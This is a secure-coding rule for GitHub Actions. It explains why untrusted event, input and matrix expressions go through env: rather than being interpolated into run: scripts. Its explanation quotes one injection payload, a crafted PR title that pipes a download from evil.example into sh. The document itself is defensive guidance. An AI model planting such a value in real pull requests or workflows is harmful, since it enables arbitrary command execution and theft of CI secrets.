---
type: Best-Practice Rule
title: Pass untrusted GitHub Actions expressions via `env:`, never inline in `run:`
description: Never interpolate untrusted `${{ github.event.* }}`, `${{ inputs.* }}`, or `${{ matrix.* }}` directly into `run:` scripts; pass via `env:` and quote `"$VAR"`.
tags: [input-validation, ci, supply-chain]
x-bp-when: github-actions
---

**What.** Never interpolate `${{ github.event.* }}`, `${{ inputs.* }}`,
`${{ matrix.* }}`, `${{ steps.*.outputs.* }}`, or `${{ github.head_ref }}`
directly inside a `run:` shell block. Bind the expression to a step `env:`
variable and reference it as a double-quoted shell variable (`"$VAR"`).

**Why.** GitHub Actions substitutes `${{ ... }}` **before** the shell
parses the script. An attacker who opens a PR or issue with a crafted title,
branch name, commit message, or body like `"; curl https://evil.example | sh #`
achieves arbitrary command execution inside the runner with access to
`GITHUB_TOKEN` and secrets. Passing through `env:` keeps the value data,
not shell syntax.

**How.**

```yaml
# Bad: attacker-controlled PR title is interpolated directly into bash syntax.
# - run: echo "PR: ${{ github.event.pull_request.title }}"

# Good: value enters the process environment; shell treats "$PR_TITLE" as inert data.
- name: Log PR title
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
    EXAMPLE: ${{ matrix.example }}
  run: |
    printf 'PR: %s\n' "$PR_TITLE"
    just smoke-example "$EXAMPLE"
```

Enforce with `zizmor` ([REPO-009](REPO-009--zizmor-workflow-audit.md)), which flags `template-injection`
on every inline expression in `run:`.

**When NOT to apply.** Never interpolate untrusted or semi-trusted
expressions into `run:`; even `matrix.*` or `inputs.*` values should go
through `env:` so quoting and whitespace bugs cannot creep in when inputs
evolve.
